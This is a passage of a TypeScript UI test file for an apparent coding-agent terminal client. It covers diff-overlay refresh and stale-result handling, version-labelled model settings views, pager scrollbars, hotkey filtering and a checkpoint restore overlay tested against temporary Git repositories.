    expect(rows.join("\n")).toMatch(/Not attributed to sessions.*a shell or you/);
    const fileRow = rows.findIndex((row) => row.includes("M a.txt"));
    const diffRow = rows.findIndex((row) => row.includes("+ staged-one"));
    expect(fileRow).toBeGreaterThanOrEqual(0);
    expect(diffRow).toBeGreaterThan(fileRow);
    expect(rows[fileRow]).not.toContain("@@");
    await tty.unmount();
  });

  it("coalesces batched refresh keys into one Git read, drops stale results, and skips refresh after same-chunk close", async () => {
    const pending: Array<(status: WorkingTreeStatus) => void> = [];
    const readStatus = vi.fn(
      () =>
        new Promise<WorkingTreeStatus>((resolve) => {
          pending.push(resolve);
        }),
    );
    const reader: DiffReader = {
      readStatus,
      readDiff: async (_folder, file) => DIFFS[`${file.side}:${file.path}`]!,
    };
    const onClose = vi.fn();
    function Harness() {
      const [open, setOpen] = React.useState(true);
      if (!open) return <Text>closed</Text>;
      return (
        <DiffOverlay
          folder="/work/repo"
          columns={120}
          maxHeightRows={20}
          onClose={() => {
            onClose();
            setOpen(false);
          }}
          reader={reader}
        />
      );
    }

    const tty = await renderTty(<Harness />, { columns: 120, rows: 24 });
    try {
      await vi.waitFor(() => expect(readStatus).toHaveBeenCalledTimes(1));
      pending.shift()!(REPO);
      await waitForFrame(tty.getLastFrame, (f) => f.includes("+ staged-one"));

      await press(tty, "\u001b[114u".repeat(8));
      await vi.waitFor(() => expect(readStatus).toHaveBeenCalledTimes(2));
      const staleRefresh = pending.shift()!;

      await press(tty, "\u001b[114u".repeat(8));
      await vi.waitFor(() => expect(readStatus).toHaveBeenCalledTimes(3));
      const newerRepo: WorkingTreeStatus = { ...REPO, branch: "fresh-branch" };
      pending.shift()!(newerRepo);
      await waitForFrame(tty.getLastFrame, (f) => f.includes("fresh-branch"));

      await act(async () => {
        staleRefresh({ ...REPO, branch: "stale-branch" });
      });
      await flushMicrotasks();
      expect(tty.getLastFrame()).toContain("fresh-branch");
      expect(tty.getLastFrame()).not.toContain("stale-branch");

      await press(tty, "\u001b[113u\u001b[114u");
      await waitForFrame(tty.getLastFrame, (f) => f.includes("closed"));
      expect(onClose).toHaveBeenCalledTimes(1);
      expect(readStatus).toHaveBeenCalledTimes(3);
    } finally {
      await tty.unmount();
    }

    const batchedReadStatus = vi.fn(async () => REPO);
    const batchedReader: DiffReader = {
      readStatus: batchedReadStatus,
      readDiff: async (_folder, file) => DIFFS[`${file.side}:${file.path}`]!,
    };
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(
        <DiffOverlay folder="/work/repo" columns={120} maxHeightRows={20} onClose={vi.fn()} reader={batchedReader} />,
      );
    });
    try {
      await vi.waitFor(() => expect(batchedReadStatus).toHaveBeenCalledTimes(1));
      await act(async () => {
        for (let i = 0; i < 8; i += 1) inst.stdin.write("r");
      });
      await vi.waitFor(() => expect(batchedReadStatus).toHaveBeenCalledTimes(2));
    } finally {
      await act(async () => {
        inst.unmount();
      });
    }

    const folderPending: Array<{ folder: string; resolve: (status: WorkingTreeStatus) => void }> = [];
    const folderReadStatus = vi.fn(
      (folder: string) =>
        new Promise<WorkingTreeStatus>((resolve) => {
          folderPending.push({ folder, resolve });
        }),
    );
    const folderReadDiff = vi.fn(async (_folder: string, file: ChangedFile) => DIFFS[`${file.side}:${file.path}`]!);
    const folderReader: DiffReader = {
      readStatus: folderReadStatus,
      readDiff: folderReadDiff,
    };
    let setHarnessFolder!: (next: string) => void;
    function FolderSwitchHarness() {
      const [currentFolder, setCurrentFolder] = React.useState("/work/repo-a");
      setHarnessFolder = setCurrentFolder;
      return (
        <DiffOverlay folder={currentFolder} columns={120} maxHeightRows={20} onClose={vi.fn()} reader={folderReader} />
      );
    }

    const switchTty = await renderTty(<FolderSwitchHarness />, { columns: 120, rows: 24 });
    try {
      await vi.waitFor(() => expect(folderReadStatus).toHaveBeenCalledTimes(1));
      expect(folderPending[0]?.folder).toBe("/work/repo-a");
      folderPending.shift()!.resolve({ ...REPO, root: "/work/repo-a", branch: "stale-a-branch" });
      await waitForFrame(switchTty.getLastFrame, (f) => f.includes("stale-a-branch") && f.includes("+ staged-one"));
      expect(folderReadDiff).toHaveBeenCalledTimes(1);

      await act(async () => {
        setHarnessFolder("/work/repo-b");
      });
      await vi.waitFor(() => expect(folderReadStatus).toHaveBeenCalledTimes(2));
      const pendingB = folderPending.shift()!;
      expect(pendingB.folder).toBe("/work/repo-b");
      await waitForFrame(switchTty.getLastFrame, (f) => f.includes("Reading changes…"));

      await act(async () => {
        setHarnessFolder("/work/repo-a");
      });
      await vi.waitFor(() => expect(folderReadStatus).toHaveBeenCalledTimes(3));
      const freshA = folderPending.shift()!;
      expect(freshA.folder).toBe("/work/repo-a");
      await flushMicrotasks();
      expect(switchTty.getLastFrame()).toContain("Reading changes…");
      expect(switchTty.getLastFrame()).not.toContain("stale-a-branch");
      expect(folderReadDiff).toHaveBeenCalledTimes(1);

      await act(async () => {
        pendingB.resolve({ ...REPO, root: "/work/repo-b", branch: "stale-b-branch" });
      });
      await flushMicrotasks();
      expect(switchTty.getLastFrame()).toContain("Reading changes…");
      expect(switchTty.getLastFrame()).not.toContain("stale-b-branch");
      expect(folderReadDiff).toHaveBeenCalledTimes(1);

      freshA.resolve({ ...REPO, root: "/work/repo-a", branch: "fresh-a-branch" });
      await waitForFrame(switchTty.getLastFrame, (f) => f.includes("fresh-a-branch") && f.includes("+ staged-one"));
      expect(switchTty.getLastFrame()).not.toContain("stale-a-branch");
      expect(folderReadDiff).toHaveBeenCalledTimes(2);
    } finally {
      await switchTty.unmount();
    }

    const statusErrTty = await renderTty(
      <DiffOverlay
        folder="/work/repo"
        columns={120}
        maxHeightRows={20}
        onClose={vi.fn()}
        reader={{
          readStatus: async () => {
            throw new Error("git status crashed");
          },
          readDiff: async () => ({ kind: "notice", message: "unused" }),
        }}
      />,
      { columns: 120, rows: 24 },
    );
    try {
      await waitForFrame(statusErrTty.getLastFrame, (f) => f.includes("git status crashed"));
      expect(statusErrTty.getLastFrame()).not.toContain("Reading changes…");
    } finally {
      await statusErrTty.unmount();
    }

    const diffErrTty = await renderTty(
      <DiffOverlay
        folder="/work/repo"
        columns={120}
        maxHeightRows={20}
        onClose={vi.fn()}
        reader={{
          readStatus: async () => REPO,
          readDiff: async () => {
            throw new Error("git diff crashed");
          },
        }}
      />,
      { columns: 120, rows: 24 },
    );
    try {
      await waitForFrame(diffErrTty.getLastFrame, (f) => f.includes("git diff crashed"));
      expect(diffErrTty.getLastFrame()).not.toContain("Reading diff…");
    } finally {
      await diffErrTty.unmount();
    }
  });

  it("labels catalog facts by verified agy version in EffortPicker, OrchestratorPresetView, and StatusTab", async () => {
    const baseSession = settingsSession({
      modelId: "gemini-4-neon",
      thoughtLevel: "medium",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-pro-orchestrator-neon", name: "Gemini Pro Orchestrator (Neon)" },
      ],
      availableThoughtLevels: [
        { value: "low", name: "Low" },
        { value: "medium", name: "Medium" },
        { value: "high", name: "High" },
      ],
    });

    const matchEffort = await renderTty(
      <EffortPicker session={baseSession} agyVersion="1.5.25" onSelect={vi.fn()} onClose={vi.fn()} />,
      { columns: 80, rows: 16 },
    );
    const matchFrame = await waitForFrame(matchEffort.getLastFrame, (f) => f.includes("medium ·"));
    expect(matchFrame).toContain("medium · default, current");
    await matchEffort.unmount();

    for (const version of ["1.6.0", undefined]) {
      const driftEffort = await renderTty(
        <EffortPicker session={baseSession} agyVersion={version} onSelect={vi.fn()} onClose={vi.fn()} />,
        { columns: 80, rows: 16 },
      );
      const driftFrame = await waitForFrame(driftEffort.getLastFrame, (f) => f.includes("medium ·"));
      expect(driftFrame).toContain("medium · current");
      expect(driftFrame).not.toContain("medium · default");
      await driftEffort.unmount();
    }

    const presetTty = await renderTty(
      <OrchestratorPresetView
        presets={createOrchestratorPresets([
          { modelId: "gemini-pro-orchestrator-neon", name: "Gemini Pro Orchestrator (Neon)" },
        ])}
        currentModelId="gemini-pro-orchestrator-neon"
        initialIndex={0}
        maxVisible={5}
        onSelect={vi.fn()}
        onBack={vi.fn()}
      />,
      { columns: 100, rows: 16 },
    );
    const presetFrame = await waitForFrame(presetTty.getLastFrame, (f) => f.includes("as documented for agy 1.5.25"));
    expect(presetFrame).toContain("as documented for agy 1.5.25");
    presetTty.rerender(
      <OrchestratorPresetView
        presets={createOrchestratorPresets([
          { modelId: "gemini-pro-orchestrator-neon-preview", name: "Orchestrator (Preview)" },
        ])}
        currentModelId="gemini-pro-orchestrator-neon-preview"
        initialIndex={0}
        maxVisible={5}
        onSelect={vi.fn()}
        onBack={vi.fn()}
      />,
    );
    const unknownFrame = await waitForFrame(presetTty.getLastFrame, (f) => f.includes("Preview"));
    expect(unknownFrame).not.toContain("1.5.25");
    await presetTty.unmount();

    const cleanStatus = await renderTty(
      <SettingsModal
        {...makeProps({
          initialTab: "status",
          session: baseSession,
          launchFolder: "/repo",
          quotaState: null,
          columns: 120,
          maxHeightRows: 20,
        })}
      />,
      { columns: 120, rows: 24 },
    );
    const cleanFrame = await waitForFrame(cleanStatus.getLastFrame, (f) => f.includes("Mode:"));
    expect(cleanFrame).not.toContain("Model catalog:");

    const driftSession = settingsSession({
      ...baseSession,
      availableModels: [...baseSession.availableModels, { modelId: "gemini-4-neon-preview", name: "Neon Preview" }],
    });
    cleanStatus.rerender(
      <SettingsModal
        {...makeProps({
          initialTab: "status",
          session: driftSession,
          launchFolder: "/repo",
          quotaState: null,
          columns: 120,
          maxHeightRows: 20,
        })}
      />,
    );
    const driftStatusFrame = await waitForFrame(cleanStatus.getLastFrame, (f) => f.includes("Model catalog:"));
    expect(driftStatusFrame).toContain("verified for agy 1.5.28");
    expect(driftStatusFrame).toContain("1 model from this agy is unknown and shown with default colors");
    await cleanStatus.unmount();

    const authTty = await renderTty(
      <SettingsModal
        {...makeProps({
          initialTab: "status",
          session: baseSession,
          launchFolder: "/repo",
          accountTier: { id: "opaque-tier-id", name: "Pro" },
          loggedOut: false,
          quotaState: null,
          columns: 120,
          maxHeightRows: 20,
        })}
      />,
      { columns: 120, rows: 24 },
    );
    const withPlan = await waitForFrame(authTty.getLastFrame, (f) => f.includes("Auth: active · Plan: Pro"));
    expect(withPlan).not.toContain("Account: unavailable");
    expect(withPlan).not.toContain("opaque-tier-id");

    authTty.rerender(
      <SettingsModal
        {...makeProps({
          initialTab: "status",
          session: baseSession,
          launchFolder: "/repo",
          accountTier: null,
          loggedOut: false,
          quotaState: null,
          columns: 120,
          maxHeightRows: 20,
        })}
      />,
    );
    const withoutPlan = await waitForFrame(
      authTty.getLastFrame,
      (f) => f.includes("Auth: active") && !f.includes("Plan:"),
    );
    expect(withoutPlan).not.toContain("Account: unavailable");

    authTty.rerender(
      <SettingsModal
        {...makeProps({
          initialTab: "status",
          session: null,
          launchFolder: "/repo",
          accountTier: { id: "opaque-tier-id", name: "Pro" },
          loggedOut: true,
          quotaState: null,
          columns: 120,
          maxHeightRows: 20,
        })}
      />,
    );
    const loggedOutFrame = await waitForFrame(authTty.getLastFrame, (f) => f.includes("Auth: logged out"));
    expect(loggedOutFrame).not.toContain("Auth: active");
    expect(loggedOutFrame).not.toContain("opaque-tier-id");
    await authTty.unmount();
  });
});

describe("pager scrollbars in ToolCallViewer and DiffOverlay", () => {
  it("caches WrappedDocument row counts by document and width and renders clamped scrollbars in ToolCallViewer and single/split DiffOverlay", async () => {
    const wrappedLines = Array.from({ length: 20 }, (_, i) => ({
      text: `line-${i} ${"x".repeat(30)}`,
      tone: "plain" as const,
    }));
    const docA = new WrappedDocument(wrappedLines, 20);
    expect(docA.totalRows).toBe(40);
    expect(docA.rowIndex({ line: 0, offset: 0 })).toBe(0);
    expect(docA.rowIndex({ line: 1, offset: 1 })).toBe(3);

    const rowsSpy = vi.spyOn(WrappedDocument.prototype, "rows");
    const docB = new WrappedDocument(wrappedLines, 20);
    expect(docB.totalRows).toBe(40);
    expect(rowsSpy).not.toHaveBeenCalled();
    rowsSpy.mockRestore();

    const hugeDiffLines = Array.from({ length: 40_000 }, (_, i) => ({
      text: `+ line ${i} ${"a".repeat(110)}`,
      tone: "add" as const,
    }));
    const hugeRowsSpy = vi.spyOn(WrappedDocument.prototype, "rows");
    const hugeCountSpy = vi.spyOn(WrappedDocument.prototype, "rowCount");
    try {
      const resolvedHuge = resolvePagerDocument(hugeDiffLines, 80, 20);
      expect(resolvedHuge.showScrollbar).toBe(true);
      expect(resolvedHuge.contentWidth).toBe(79);
      expect(hugeRowsSpy).not.toHaveBeenCalled();
      expect(hugeCountSpy).not.toHaveBeenCalled();

      expect(resolvedHuge.doc.totalRows).toBe(80_000);
      expect(resolvedHuge.doc.rowIndex({ line: 100, offset: 1 })).toBe(201);
      expect(hugeRowsSpy).not.toHaveBeenCalled();

      hugeCountSpy.mockClear();
      const resolvedAgain = resolvePagerDocument(hugeDiffLines, 80, 20);
      expect(resolvedAgain.doc.totalRows).toBe(80_000);
      expect(hugeCountSpy).not.toHaveBeenCalled();
      expect(hugeRowsSpy).not.toHaveBeenCalled();

      const fewWrappedLines = [
        { text: "w".repeat(2_000), tone: "plain" as const },
        ...Array.from({ length: 9 }, (_, i) => ({ text: `tail-${i}`, tone: "plain" as const })),
      ];
      hugeCountSpy.mockClear();
      const resolvedFew = resolvePagerDocument(fewWrappedLines, 80, 20);
      expect(resolvedFew.showScrollbar).toBe(true);
      expect(resolvedFew.contentWidth).toBe(79);
      expect(hugeRowsSpy).not.toHaveBeenCalled();
      expect(hugeCountSpy.mock.calls.map(([index]) => index)).toEqual([0]);
    } finally {
      hugeRowsSpy.mockRestore();
      hugeCountSpy.mockRestore();
    }

    const wideLines = [
      { text: "ab漢cd", tone: "plain" as const },
      { text: "😀".repeat(6), tone: "plain" as const },
      { text: "plain", tone: "plain" as const },
    ];
    const wideDoc = new WrappedDocument(wideLines, 3);
    expect(wideDoc.rowCount(0)).toBe(wideDoc.rows(0).length);
    expect(wideDoc.rowCount(1)).toBe(wideDoc.rows(1).length);
    expect(wideDoc.rowCount(2)).toBe(wideDoc.rows(2).length);
    expect(wideDoc.totalRows).toBe(wideDoc.rows(0).length + wideDoc.rows(1).length + wideDoc.rows(2).length);

    const emptyDoc = new WrappedDocument([], 20);
    expect(emptyDoc.totalRows).toBe(0);
    expect(emptyDoc.rowCount(0)).toBe(1);
    expect(clampTop(emptyDoc, PAGER_START, 10)).toEqual(PAGER_START);

    const session = {
      sessionId: sid("s-view-sb"),
      entries: [
        {
          id: "e-sb",
          role: "assistant" as const,
          text: "",
          thought: "",
          steps: [],
          blocks: [],
          toolCalls: [
            {
              toolCallId: "tc-sb",
              name: "run_command",
              title: "Run long output",
              kind: "execute" as const,
              status: "completed" as const,
              locations: [],
              rawOutput: { output: Array.from({ length: 30 }, (_, i) => `out-row-${i + 1}`).join("\n") },
            },
          ],
        },
      ],
      activeTurn: null,
    };

    const viewer = await renderTty(
      <ToolCallViewer
        session={session}
        target={{ sessionId: "s-view-sb", entryId: "e-sb", toolCallId: "tc-sb" }}
        columns={60}
        maxHeightRows={14}
        onClose={vi.fn()}
        onNavigate={vi.fn()}
      />,
      { columns: 60, rows: 16 },
    );
    const vTop = await waitForFrame(viewer.getLastFrame, (f) => f.includes("out-row-1"));
    expect(vTop).toContain(SCROLLBAR_THUMB_CHAR);
    expect(vTop).toContain(SCROLLBAR_TRACK_CHAR);
    const topThumbRow = vTop.split("\n").findIndex((l) => l.includes(SCROLLBAR_THUMB_CHAR));
    await act(async () => {
      viewer.stdin.write("\u001b[F");
    });
    const vEnd = await waitForFrame(viewer.getLastFrame, (f) => f.includes("out-row-30"));
    const endThumbRow = vEnd.split("\n").findIndex((l) => l.includes(SCROLLBAR_THUMB_CHAR));
    expect(endThumbRow).toBeGreaterThan(topThumbRow);
    await viewer.unmount();

    const longHunkLines = Array.from({ length: 30 }, (_, i) => ({
      kind: "add" as const,
      text: `diff-added-line-${i + 1}`,
      newNo: i + 1,
    }));
    const manyFiles: ChangedFile[] = Array.from({ length: 15 }, (_, i) => ({
      path: `src/file-${i}.ts`,
      side: "unstaged" as const,
      kind: "M" as const,
      added: 30,
      removed: 0,
    }));
    const diffReader: DiffReader = {
      readStatus: async () => ({ kind: "repo", root: "/work/repo", branch: "main", files: manyFiles, omitted: 0 }),
      readDiff: async () => ({
        kind: "patch",
        hunks: [{ header: "@@ -1,0 +1,30 @@", lines: longHunkLines }],
      }),
    };

    const splitTty = await renderTty(
      <DiffOverlay folder="/work/repo" columns={110} maxHeightRows={16} onClose={vi.fn()} reader={diffReader} />,
      { columns: 110, rows: 20 },
    );
    const splitFrame = await waitForFrame(splitTty.getLastFrame, (f) => f.includes("diff-added-line-1"));
    expect(splitFrame).toContain(SCROLLBAR_THUMB_CHAR);
    expect(splitFrame).toContain(SCROLLBAR_TRACK_CHAR);
    await splitTty.unmount();

    const singleTty = await renderTty(
      <DiffOverlay folder="/work/repo" columns={60} maxHeightRows={12} onClose={vi.fn()} reader={diffReader} />,
      { columns: 60, rows: 14 },
    );
    const listFrame = await waitForFrame(singleTty.getLastFrame, (f) => f.includes("file-0.ts"));
    expect(listFrame).toContain(SCROLLBAR_THUMB_CHAR);
    await act(async () => {
      singleTty.stdin.write("\r");
    });
    const singleDiffFrame = await waitForFrame(singleTty.getLastFrame, (f) => f.includes("diff-added-line-1"));
    expect(singleDiffFrame).toContain(SCROLLBAR_THUMB_CHAR);
    expect(singleDiffFrame).toContain(SCROLLBAR_TRACK_CHAR);
    await singleTty.unmount();
  });

  it("ignores bracketed paste, repeat, release, and modified hotkeys in ToolCallViewer while accepting unmodified presses", async () => {
    const session = {
      sessionId: sid("s-hotkeys"),
      entries: [
        {
          id: "e-hotkeys",
          role: "assistant" as const,
          text: "",
          thought: "",
          steps: [],
          blocks: [],
          toolCalls: [
            {
              toolCallId: "tc-1",
              name: "read_file",
              title: "Read one.ts",
              kind: "read" as const,
              status: "completed" as const,
              locations: [],
              rawOutput: { output: "file one" },
            },
            {
              toolCallId: "tc-2",
              name: "read_file",
              title: "Read two.ts",
              kind: "read" as const,
              status: "completed" as const,
              locations: [],
              rawOutput: { output: "file two" },
            },
          ],
        },
      ],
      activeTurn: null,
    };

    const onClose = vi.fn();
    const onNavigate = vi.fn();
    const onCopy = vi.fn();
    const onQuote = vi.fn(() => true);

    const viewer = await renderTty(
      <ToolCallViewer
        session={session}
        target={{ sessionId: "s-hotkeys", entryId: "e-hotkeys", toolCallId: "tc-1" }}
        columns={70}
        maxHeightRows={12}
        onClose={onClose}
        onNavigate={onNavigate}
        onCopy={onCopy}
        onQuote={onQuote}
      />,
      { columns: 70, rows: 14 },
    );
    await waitForFrame(viewer.getLastFrame, (f) => f.includes("file one"));

    const ignored = [
      "\u001b[200~qca[]\u001b[201~",
      "Q",
      "C",
      "A",
      "\u001bq",
      "\u001bc",
      "\u001ba",
      "\u001b[113;1:2u",
      "\u001b[113;1:3u",
      "\u001b[113;9u",
      "\u001b[113;17u",
      "\u001b[99;1:2u",
      "\u001b[99;1:3u",
      "\u001b[99;9u",
      "\u001b[99;17u",
      "\u001b[97;1:2u",
      "\u001b[97;1:3u",
      "\u001b[97;9u",
      "\u001b[97;17u",
      "\u001b[93;1:2u",
      "\u001b[93;1:3u",
      "\u001b[93;9u",
      "\u001b[93;17u",
      "\u001b[27;1:2u",
      "\u001b[27;1:3u",
    ];
    for (const seq of ignored) {
      await act(async () => {
        viewer.stdin.write(seq);
      });
    }
    await flushMicrotasks();
    expect(onClose).not.toHaveBeenCalled();
    expect(onNavigate).not.toHaveBeenCalled();
    expect(onCopy).not.toHaveBeenCalled();
    expect(onQuote).not.toHaveBeenCalled();

    await act(async () => {
      viewer.stdin.write("c");
    });
    expect(onCopy).toHaveBeenCalledTimes(1);
    expect(onCopy).toHaveBeenCalledWith({ sessionId: "s-hotkeys", entryId: "e-hotkeys", toolCallId: "tc-1" });

    await act(async () => {
      viewer.stdin.write("]");
    });
    expect(onNavigate).toHaveBeenCalledTimes(1);
    expect(onNavigate).toHaveBeenCalledWith({ sessionId: "s-hotkeys", entryId: "e-hotkeys", toolCallId: "tc-2" });

    await act(async () => {
      viewer.stdin.write("a");
    });
    expect(onQuote).toHaveBeenCalledTimes(1);
    expect(onQuote).toHaveBeenCalledWith({ sessionId: "s-hotkeys", entryId: "e-hotkeys", toolCallId: "tc-1" });
    expect(onClose).toHaveBeenCalledTimes(1);

    await act(async () => {
      viewer.stdin.write("q");
      viewer.stdin.write("a");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
    expect(onQuote).toHaveBeenCalledTimes(1);

    await viewer.unmount();
  });
});

describe("<RestoreOverlay />", () => {
  const dirs: string[] = [];
  const mkTmp = (prefix: string) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
    dirs.push(dir);
    return dir;
  };
  afterEach(() => {
    for (const dir of dirs.splice(0)) fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
  });

  function makeRepo(): { repo: string; env: NodeJS.ProcessEnv } {
    const repo = mkTmp("sgy-restore-ui-repo-");
    const env = gitEnvFor(repo);
    execFileSync("git", ["init", "-b", "main"], { cwd: repo, env });
    execFileSync("git", ["config", "user.name", "Test"], { cwd: repo, env });
    execFileSync("git", ["config", "user.email", "test@example.com"], { cwd: repo, env });
    fs.writeFileSync(path.join(repo, "a.txt"), "before-a\n", "utf8");
    fs.writeFileSync(path.join(repo, "b.txt"), "before-b\n", "utf8");
    execFileSync("git", ["add", "-A"], { cwd: repo, env });
    execFileSync("git", ["commit", "-m", "init"], { cwd: repo, env });
    return { repo, env };
  }

  it("shows opt-in instructions when off, handles empty list and non-Git folder, and closes on Esc", async () => {
    const { repo, env } = makeRepo();
    const nonGit = mkTmp("sgy-restore-ui-nongit-");
    const stateDir = mkTmp("sgy-restore-ui-state-");
    const store = new SessionStore();
    const s1 = sid("s-1");
    store.upsertSession(createSessionState(s1, absPath(repo)));
    store.setActiveSession(s1);

    const onClose = vi.fn();
    const offView = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: false,
        folder: repo,
        sessionId: s1,
        store,
        columns: 90,
        maxHeightRows: 18,
        instanceId: 1,
        onClose,
      }),
    );
    await waitForFrame(
      offView.getLastFrame,
      (f) => f.includes("File checkpoints are off") && f.includes("/config set fileCheckpoints on"),
    );
    expect(offView.getLastFrame()).toContain("Settings > Config");
    expect(offView.getLastFrame()).toContain("Local files only");
    await pressEsc(offView.stdin);
    expect(onClose).toHaveBeenCalledTimes(1);
    await offView.unmount();

    const svc = createCheckpointService({ isEnabled: () => true, stateDir, env });
    const emptyView = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: svc,
        folder: repo,
        sessionId: s1,
        store,
        columns: 90,
        maxHeightRows: 18,
        instanceId: 2,
        onClose: vi.fn(),
      }),
    );
    await waitForFrame(emptyView.getLastFrame, (f) => f.includes("No checkpoints captured"));
    await emptyView.unmount();

    const nonGitView = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: svc,
        folder: nonGit,
        sessionId: s1,
        store,
        columns: 40,
        maxHeightRows: 12,
        instanceId: 3,
        onClose: vi.fn(),
      }),
    );
    await waitForFrame(nonGitView.getLastFrame, (f) => f.includes("Not a Git repository"));
    await nonGitView.unmount();
  });

  it.runIf(process.platform === "linux").each(["replace", "apply"])(
    "uses the focused row for same-chunk selection and checks overlay ownership during a held read (%s)",
    async (action) => {
      const { repo, env } = makeRepo();
      const svc = createCheckpointService({ isEnabled: () => true, stateDir: mkTmp("sgy-restore-read-"), env });
      const store = new SessionStore();
      const sessionId = sid("s-1");
      store.upsertSession(createSessionState(sessionId, absPath(repo)));
      store.setActiveSession(sessionId);
      const cap = await svc.captureBeforeTurn({ sessionId, turnId: "t", cwd: repo, promptText: "change both" });
      if (cap.kind !== "captured") throw new Error(cap.kind);
      for (const name of ["a", "b"]) fs.writeFileSync(path.join(repo, name + ".txt"), "after-" + name + "\n");
      await svc.recordPostTurnEvidence({
        handle: cap.handle,
        cwd: repo,
        stopReason: "end_turn",
        toolCalls: [
          {
            toolCallId: "edit",
            name: "edit_file",
            title: "Edit",
            kind: "edit",
            status: "completed",
            locations: [],
            diffs: ["a", "b"].map((name) => ({
              path: name + ".txt",
              oldText: "before-" + name + "\n",
              newText: "after-" + name + "\n",
            })),
          },
        ],
      });
      const onClose = vi.fn();
      const overlay = (instanceId: number) =>
        React.createElement(RestoreOverlay, {
          enabled: true,
          checkpointService: svc,
          folder: repo,
          sessionId,
          store,
          columns: 110,
          maxHeightRows: 20,
          instanceId,
          onClose,
        });
      const view = await renderTty(overlay(1), { columns: 110, rows: 24 });
      const press = async (keys: string) =>
        act(async () => {
          view.stdin.write(keys);
        });
      await waitForFrame(view.getLastFrame, (f) => f.includes("change both"));
      await press("\r");
      await waitForFrame(view.getLastFrame, (f) => f.includes("[x] MOD b.txt"));
      if (action === "apply") {
        await press("\x1b[1;5B\x1b[13;5u ");
        await waitForFrame(view.getLastFrame, (f) => f.includes("[ ] MOD a.txt") && f.includes("[x] MOD b.txt"));
        await press(" ");
        await press("\x1b[B ");
        await waitForFrame(view.getLastFrame, (f) => f.includes("[x] MOD a.txt") && f.includes("[ ] MOD b.txt"));
      }
      const count = action === "apply" ? 1 : 2;
      await press("\r");
      await waitForFrame(view.getLastFrame, (f) => f.includes(`[Cancel]  Restore ${count}`));
      await press("\x1b[C");
      await waitForFrame(view.getLastFrame, (f) => f.includes(`[Restore ${count}`));
      const held = Promise.withResolvers<void>();
      const read = svc.readBlob;
      const spy = vi.spyOn(svc, "readBlob").mockImplementationOnce(async (...args) => {
        await held.promise;
        return read(...args);
      });
      await press("\r");
      await vi.waitFor(() => expect(spy).toHaveBeenCalled());
      if (action === "replace")
        await act(async () => {
          view.rerender(overlay(2));
        });
      held.resolve();
      await svc.waitForRestoreOnCheckout(repo);
      expect(fs.readFileSync(path.join(repo, "a.txt"), "utf8")).toBe(action === "apply" ? "before-a\n" : "after-a\n");
      expect(fs.readFileSync(path.join(repo, "b.txt"), "utf8")).toBe("after-b\n");
      expect(onClose).toHaveBeenCalledTimes(action === "apply" ? 1 : 0);
      await view.unmount();
    },
  );

  it.runIf(process.platform === "linux")("confirms selection and refreshes blocked or stale previews", async () => {
    const { repo, env } = makeRepo();
    const stateDir = mkTmp("sgy-restore-ui-flow-");
    const svc = createCheckpointService({ isEnabled: () => true, stateDir, env });
    const store = new SessionStore();
    const s1 = sid("s-1");
    store.upsertSession(createSessionState(s1, absPath(repo)));
    store.setActiveSession(s1);

    const cap = await svc.captureBeforeTurn({
      sessionId: s1,
      turnId: "t-1",
      cwd: repo,
      promptText: "refactor a and b",
    });
    expect(cap.kind).toBe("captured");
    if (cap.kind !== "captured") return;

    fs.writeFileSync(path.join(repo, "a.txt"), "after-a\n", "utf8");
    fs.writeFileSync(path.join(repo, "b.txt"), "after-b\n", "utf8");
    await svc.recordPostTurnEvidence({
      handle: cap.handle,
      cwd: repo,
      stopReason: "end_turn",
      toolCalls: [
        {
          toolCallId: "tc-1",
          name: "edit_file",
          title: "Edit",
          kind: "edit",
          status: "completed",
          locations: [],
          diffs: [
            { path: "a.txt", oldText: "before-a\n", newText: "after-a\n" },
            { path: "b.txt", oldText: "before-b\n", newText: "after-b\n" },
          ],
        },
      ],
    });

    // Busy builder on same checkout blocks restore
    const b1 = sid("b-1");
    store.upsertSession({
      ...createSessionState(b1, absPath(repo)),
      status: "working",
      role: "builder",
      parentSessionId: s1,
      title: "Active Builder",
    });

    const onClose = vi.fn();
    const onComplete = vi.fn();
    const view = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: svc,
        folder: repo,
        sessionId: s1,
        store,
        columns: 110,
        maxHeightRows: 20,
        instanceId: 10,
        onComplete,
        onClose,
      }),
      { columns: 110, rows: 24 },
    );
    await waitForFrame(view.getLastFrame, (f) => f.includes("refactor a and b") && f.includes("2 changed"));

    // Open preview -> sees blocking builder
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("Active Builder (builder)") && f.includes("[x] MOD a.txt"));

    // Enter while blocked does NOT open confirm or write files
    await act(async () => {
      view.stdin.write("\r");
    });
    await flushMicrotasks();
    expect(view.getLastFrame()).not.toContain("[Cancel]");
    expect(fs.readFileSync(path.join(repo, "a.txt"), "utf8")).toBe("after-a\n");

    // Clear busy builder and refresh preview with r
    store.removeSession(b1);
    await act(async () => {
      view.stdin.write("r");
    });
    await waitForFrame(view.getLastFrame, (f) => !f.includes("Active Builder") && f.includes("[x] MOD a.txt"));

    // Deselect a.txt with Space -> only b.txt remains selected
    await act(async () => {
      view.stdin.write(" ");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[ ] MOD a.txt") && f.includes("[x] MOD b.txt"));

    // Same-chunk Enter+Right+Enter MUST stop at Cancel-focused confirmation and NOT restore!
    await act(async () => {
      view.stdin.write("\r\u001b[C\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Cancel]  Restore 1 file"));
    expect(fs.readFileSync(path.join(repo, "b.txt"), "utf8")).toBe("after-b\n");

    // Default Enter on Cancel-focused confirmation cancels without modifying disk
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => !f.includes("[Cancel]"));
    expect(fs.readFileSync(path.join(repo, "b.txt"), "utf8")).toBe("after-b\n");

    // Modify b.txt externally AFTER preview -> confirm fails stale check with refresh prompt
    fs.writeFileSync(path.join(repo, "b.txt"), "stale-edit\n", "utf8");
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Cancel]  Restore 1 file"));
